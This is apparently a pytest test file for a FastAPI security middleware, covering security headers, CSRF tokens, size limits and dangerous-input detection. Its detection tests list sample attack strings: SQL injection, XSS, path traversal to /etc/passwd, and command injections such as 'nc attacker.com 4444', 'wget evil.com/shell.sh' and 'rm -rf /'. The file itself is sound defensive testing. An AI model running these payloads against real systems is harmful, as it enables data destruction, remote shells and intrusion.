"""
Tests for security middleware functionality.

This module tests:
- Input validation and sanitization
- CSRF protection
- Content type validation
- Request size limits
- Dangerous pattern detection
"""

import pytest
import json
from unittest.mock import MagicMock, patch

from fastapi import FastAPI, Request
from fastapi.testclient import TestClient
from starlette.middleware.base import BaseHTTPMiddleware

from middleware.security_middleware import SecurityMiddleware, generate_csrf_token_for_user
from models.auth import AuthContext
from utils.errors import ValidationError, AuthorizationError


class TestSecurityMiddleware:
    """Test security middleware functionality."""
    
    @pytest.fixture
    def app_with_security_middleware(self):
        """Create FastAPI app with security middleware."""
        app = FastAPI()
        
        # Add security middleware
        app.add_middleware(SecurityMiddleware)
        
        @app.get("/test")
        async def test_endpoint():
            return {"message": "success"}
        
        @app.post("/test")
        async def test_post_endpoint():
            return {"message": "success"}
        
        @app.post("/auth/logout")
        async def logout_endpoint():
            return {"message": "logout"}
        
        return app
    
    def test_security_headers_added(self, app_with_security_middleware):
        """Test that security headers are added to responses."""
        client = TestClient(app_with_security_middleware)
        response = client.get("/test")
        
        assert response.status_code == 200
        assert "X-Content-Type-Options" in response.headers
        assert "X-Frame-Options" in response.headers
        assert "X-XSS-Protection" in response.headers
        assert "Referrer-Policy" in response.headers
        
        assert response.headers["X-Content-Type-Options"] == "nosniff"
        assert response.headers["X-Frame-Options"] == "DENY"
    
    def test_url_length_validation(self, app_with_security_middleware):
        """Test URL length validation."""
        client = TestClient(app_with_security_middleware)
        
        # Create very long URL
        long_path = "/test?" + "a" * 3000
        
        response = client.get(long_path)
        assert response.status_code == 400
        
        response_data = response.json()
        assert response_data["error_code"] == "URL_TOO_LONG"
    
    def test_null_byte_detection(self, app_with_security_middleware):
        """Test null byte detection in URL."""
        client = TestClient(app_with_security_middleware)
        
        # This would be handled by the test client, but we can test the validation logic
        middleware = SecurityMiddleware(None)
        
        # Mock request with null byte
        mock_request = MagicMock()
        mock_request.url = MagicMock()
        mock_request.url.__str__ = lambda: "/test\x00path"
        mock_request.method = "GET"
        
        with pytest.raises(ValidationError) as exc_info:
            import asyncio
            asyncio.run(middleware._validate_request_structure(mock_request))
        
        assert exc_info.value.error_code == "INVALID_URL_FORMAT"
    
    def test_invalid_http_method(self, app_with_security_middleware):
        """Test invalid HTTP method validation."""
        middleware = SecurityMiddleware(None)
        
        # Mock request with invalid method
        mock_request = MagicMock()
        mock_request.url = MagicMock()
        mock_request.url.__str__ = lambda: "/test"
        mock_request.method = "INVALID"
        
        with pytest.raises(ValidationError) as exc_info:
            import asyncio
            asyncio.run(middleware._validate_request_structure(mock_request))
        
        assert exc_info.value.error_code == "INVALID_HTTP_METHOD"
    
    def test_content_type_validation(self, app_with_security_middleware):
        """Test content type validation."""
        client = TestClient(app_with_security_middleware)
        
        # Test invalid content type for JSON endpoint
        response = client.post(
            "/test",
            data="test data",
            headers={"Content-Type": "text/html"}
        )
        
        assert response.status_code == 400
        response_data = response.json()
        assert response_data["error_code"] == "INVALID_CONTENT_TYPE"
    
    def test_valid_json_request(self, app_with_security_middleware):
        """Test valid JSON request passes validation."""
        client = TestClient(app_with_security_middleware)
        
        response = client.post(
            "/test",
            json={"message": "hello world"},
            headers={"Content-Type": "application/json"}
        )
        
        assert response.status_code == 200


class TestDangerousPatternDetection:
    """Test dangerous pattern detection."""
    
    @pytest.fixture
    def middleware(self):
        """Create security middleware instance."""
        return SecurityMiddleware(None)
    
    def test_sql_injection_detection(self, middleware):
        """Test SQL injection pattern detection."""
        dangerous_inputs = [
            "'; DROP TABLE users; --",
            "1' OR '1'='1",
            "UNION SELECT * FROM passwords",
            "exec(xp_cmdshell('dir'))"
        ]
        
        for dangerous_input in dangerous_inputs:
            assert middleware._contains_dangerous_patterns(dangerous_input) == True
    
    def test_xss_detection(self, middleware):
        """Test XSS pattern detection."""
        dangerous_inputs = [
            "<script>alert('xss')</script>",
            "javascript:alert('xss')",
            "<iframe src='evil.com'></iframe>",
            "onload=alert('xss')"
        ]
        
        for dangerous_input in dangerous_inputs:
            assert middleware._contains_dangerous_patterns(dangerous_input) == True
    
    def test_path_traversal_detection(self, middleware):
        """Test path traversal pattern detection."""
        dangerous_inputs = [
            "../../../etc/passwd",
            "..\\..\\windows\\system32",
            "%2e%2e%2f%2e%2e%2f",
            "....//....//etc/passwd"
        ]
        
        for dangerous_input in dangerous_inputs:
            assert middleware._contains_dangerous_patterns(dangerous_input) == True
    
    def test_command_injection_detection(self, middleware):
        """Test command injection pattern detection."""
        dangerous_inputs = [
            "; rm -rf /",
            "| nc attacker.com 4444",
            "&& wget evil.com/shell.sh",
            "|| curl evil.com"
        ]
        
        for dangerous_input in dangerous_inputs:
            assert middleware._contains_dangerous_patterns(dangerous_input) == True
    
    def test_safe_inputs(self, middleware):
        """Test that safe inputs are not flagged."""
        safe_inputs = [
            "hello world",
            "user@example.com",
            "Product name with spaces",
            "Price: $19.99",
            "Size: Large (XL)",
            "Color: Blue/Green"
        ]
        
        for safe_input in safe_inputs:
            assert middleware._contains_dangerous_patterns(safe_input) == False


class TestParameterValidation:
    """Test URL parameter validation."""
    
    @pytest.fixture
    def middleware(self):
        """Create security middleware instance."""
        return SecurityMiddleware(None)
    
    def test_safe_parameter_names(self, middleware):
        """Test safe parameter name validation."""
        safe_names = [
            "user_id",
            "product-name",
            "category.type",
            "page123",
            "sort_order"
        ]
        
        for name in safe_names:
            assert middleware._is_safe_parameter_name(name) == True
    
    def test_unsafe_parameter_names(self, middleware):
        """Test unsafe parameter name validation."""
        unsafe_names = [
            "user id",  # space
            "param;name",  # semicolon
            "param<script>",  # angle brackets
            "param()",  # parentheses
            "param[0]"  # square brackets
        ]
        
        for name in unsafe_names:
            assert middleware._is_safe_parameter_name(name) == False
    
    @pytest.mark.asyncio
    async def test_parameter_value_validation(self, middleware):
        """Test parameter value validation."""
        # Mock request with dangerous parameter values
        mock_request = MagicMock()
        mock_request.query_params = {
            "safe_param": "normal_value",
            "dangerous_param": "'; DROP TABLE users; --"
        }
        mock_request.url = MagicMock()
        mock_request.url.path = "/test"
        
        with pytest.raises(ValidationError) as exc_info:
            await middleware._validate_url_parameters(mock_request)
        
        assert exc_info.value.error_code == "DANGEROUS_PARAMETER_CONTENT"


class TestJSONValidation:
    """Test JSON content validation."""
    
    @pytest.fixture
    def middleware(self):
        """Create security middleware instance."""
        return SecurityMiddleware(None)
    
    def test_safe_json_validation(self, middleware):
        """Test validation of safe JSON content."""
        safe_data = {
            "user": "john_doe",
            "message": "Hello world!",
            "items": ["item1", "item2"],
            "metadata": {
                "timestamp": "2024-01-01T00:00:00Z",
                "version": 1
            }
        }
        
        # Should not raise exception
        middleware._validate_json_content(safe_data)
    
    def test_dangerous_json_key_validation(self, middleware):
        """Test validation of dangerous JSON keys."""
        dangerous_data = {
            "'; DROP TABLE users; --": "value"
        }
        
        with pytest.raises(ValidationError) as exc_info:
            middleware._validate_json_content(dangerous_data)
        
        assert exc_info.value.error_code == "DANGEROUS_JSON_KEY"
    
    def test_dangerous_json_value_validation(self, middleware):
        """Test validation of dangerous JSON values."""
        dangerous_data = {
            "message": "<script>alert('xss')</script>"
        }
        
        with pytest.raises(ValidationError) as exc_info:
            middleware._validate_json_content(dangerous_data)
        
        assert exc_info.value.error_code == "DANGEROUS_JSON_VALUE"
    
    def test_nested_json_validation(self, middleware):
        """Test validation of nested JSON structures."""
        dangerous_data = {
            "user": {
                "profile": {
                    "bio": "'; DROP TABLE users; --"
                }
            }
        }
        
        with pytest.raises(ValidationError) as exc_info:
            middleware._validate_json_content(dangerous_data)
        
        assert exc_info.value.error_code == "DANGEROUS_JSON_VALUE"
    
    def test_json_array_validation(self, middleware):
        """Test validation of JSON arrays."""
        dangerous_data = {
            "items": ["safe_item", "<script>alert('xss')</script>"]
        }
        
        with pytest.raises(ValidationError) as exc_info:
            middleware._validate_json_content(dangerous_data)
        
        assert exc_info.value.error_code == "DANGEROUS_JSON_VALUE"


class TestCSRFProtection:
    """Test CSRF protection functionality."""
    
    def test_csrf_token_generation(self):
        """Test CSRF token generation."""
        auth_context = AuthContext(
            user_id="user123",
            tenant_id="tenant456",
            session_id="session789"
        )
        
        token1 = generate_csrf_token_for_user(auth_context)
        token2 = generate_csrf_token_for_user(auth_context)
        
        # Same context should generate same token
        assert token1 == token2
        assert len(token1) == 32  # SHA256 hash truncated to 32 chars
    
    def test_csrf_token_different_users(self):
        """Test that different users get different CSRF tokens."""
        auth_context1 = AuthContext(
            user_id="user123",
            tenant_id="tenant456",
            session_id="session789"
        )
        
        auth_context2 = AuthContext(
            user_id="user456",
            tenant_id="tenant456",
            session_id="session123"
        )
        
        token1 = generate_csrf_token_for_user(auth_context1)
        token2 = generate_csrf_token_for_user(auth_context2)
        
        assert token1 != token2
    
    @pytest.mark.asyncio
    async def test_csrf_validation_missing_token(self):
        """Test CSRF validation with missing token."""
        middleware = SecurityMiddleware(None)
        
        # Mock request requiring CSRF protection
        mock_request = MagicMock()
        mock_request.method = "POST"
        mock_request.url = MagicMock()
        mock_request.url.path = "/auth/logout"
        mock_request.headers = {}
        mock_request.state = MagicMock()
        mock_request.state.auth = AuthContext(
            user_id="user123",
            tenant_id="tenant456",
            session_id="session789"
        )
        
        with pytest.raises(AuthorizationError) as exc_info:
            await middleware._validate_csrf_token(mock_request)
        
        assert exc_info.value.error_code == "CSRF_TOKEN_MISSING"
    
    @pytest.mark.asyncio
    async def test_csrf_validation_invalid_token(self):
        """Test CSRF validation with invalid token."""
        middleware = SecurityMiddleware(None)
        
        auth_context = AuthContext(
            user_id="user123",
            tenant_id="tenant456",
            session_id="session789"
        )
        
        # Mock request with invalid CSRF token
        mock_request = MagicMock()
        mock_request.method = "POST"
        mock_request.url = MagicMock()
        mock_request.url.path = "/auth/logout"
        mock_request.headers = {"X-CSRF-Token": "invalid_token"}
        mock_request.state = MagicMock()
        mock_request.state.auth = auth_context
        
        with pytest.raises(AuthorizationError) as exc_info:
            await middleware._validate_csrf_token(mock_request)
        
        assert exc_info.value.error_code == "CSRF_TOKEN_INVALID"
    
    @pytest.mark.asyncio
    async def test_csrf_validation_valid_token(self):
        """Test CSRF validation with valid token."""
        middleware = SecurityMiddleware(None)
        
        auth_context = AuthContext(
            user_id="user123",
            tenant_id="tenant456",
            session_id="session789"
        )
        
        # Generate valid CSRF token
        valid_token = middleware._generate_csrf_token(auth_context)
        
        # Mock request with valid CSRF token
        mock_request = MagicMock()
        mock_request.method = "POST"
        mock_request.url = MagicMock()
        mock_request.url.path = "/auth/logout"
        mock_request.headers = {"X-CSRF-Token": valid_token}
        mock_request.state = MagicMock()
        mock_request.state.auth = auth_context
        
        # Should not raise exception
        await middleware._validate_csrf_token(mock_request)


class TestRequestBodyValidation:
    """Test request body validation."""
    
    @pytest.fixture
    def middleware(self):
        """Create security middleware instance."""
        return SecurityMiddleware(None)
    
    @pytest.mark.asyncio
    async def test_json_body_validation(self, middleware):
        """Test JSON body validation."""
        # Mock request with valid JSON body
        mock_request = MagicMock()
        mock_request.headers = {"content-type": "application/json"}
        mock_request.body = AsyncMock(return_value=b'{"message": "hello"}')
        
        # Should not raise exception
        await middleware._validate_request_body(mock_request)
    
    @pytest.mark.asyncio
    async def test_invalid_json_body(self, middleware):
        """Test invalid JSON body validation."""
        # Mock request with invalid JSON
        mock_request = MagicMock()
        mock_request.headers = {"content-type": "application/json"}
        mock_request.body = AsyncMock(return_value=b'{"invalid": json}')
        
        with pytest.raises(ValidationError) as exc_info:
            await middleware._validate_request_body(mock_request)
        
        assert exc_info.value.error_code == "INVALID_JSON"
    
    @pytest.mark.asyncio
    async def test_dangerous_json_body(self, middleware):
        """Test dangerous content in JSON body."""
        dangerous_json = json.dumps({
            "message": "<script>alert('xss')</script>"
        })
        
        # Mock request with dangerous JSON
        mock_request = MagicMock()
        mock_request.headers = {"content-type": "application/json"}
        mock_request.body = AsyncMock(return_value=dangerous_json.encode())
        
        with pytest.raises(ValidationError) as exc_info:
            await middleware._validate_request_body(mock_request)
        
        assert exc_info.value.error_code == "DANGEROUS_BODY_CONTENT"
    
    @pytest.mark.asyncio
    async def test_body_size_limit(self, middleware):
        """Test request body size limit."""
        # Create large body
        large_body = b"x" * (11 * 1024 * 1024)  # 11MB
        
        # Mock request with large body
        mock_request = MagicMock()
        mock_request.headers = {"content-type": "application/json"}
        mock_request.body = AsyncMock(return_value=large_body)
        
        with pytest.raises(ValidationError) as exc_info:
            await middleware._validate_request_body(mock_request)
        
        assert exc_info.value.error_code == "BODY_TOO_LARGE"


class TestSecurityMiddlewareIntegration:
    """Test security middleware integration."""
    
    @pytest.fixture
    def app_with_auth_and_security(self):
        """Create app with both auth and security middleware."""
        app = FastAPI()
        
        # Mock auth middleware that sets request.state.auth
        class MockAuthMiddleware(BaseHTTPMiddleware):
            async def dispatch(self, request, call_next):
                # Set mock auth context
                request.state.auth = AuthContext(
                    user_id="user123",
                    tenant_id="tenant456",
                    session_id="session789"
                )
                return await call_next(request)
        
        app.add_middleware(SecurityMiddleware)
        app.add_middleware(MockAuthMiddleware)
        
        @app.post("/auth/logout")
        async def logout_endpoint():
            return {"message": "logout"}
        
        return app
    
    def test_csrf_protection_integration(self, app_with_auth_and_security):
        """Test CSRF protection integration with auth."""
        client = TestClient(app_with_auth_and_security)
        
        # Request without CSRF token should fail
        response = client.post("/auth/logout")
        assert response.status_code == 403
        
        response_data = response.json()
        assert response_data["error_code"] == "CSRF_TOKEN_MISSING"
    
    def test_csrf_protection_with_valid_token(self, app_with_auth_and_security):
        """Test CSRF protection with valid token."""
        # Generate valid CSRF token
        auth_context = AuthContext(
            user_id="user123",
            tenant_id="tenant456",
            session_id="session789"
        )
        csrf_token = generate_csrf_token_for_user(auth_context)
        
        client = TestClient(app_with_auth_and_security)
        
        # Request with valid CSRF token should succeed
        response = client.post(
            "/auth/logout",
            headers={"X-CSRF-Token": csrf_token}
        )
        assert response.status_code == 200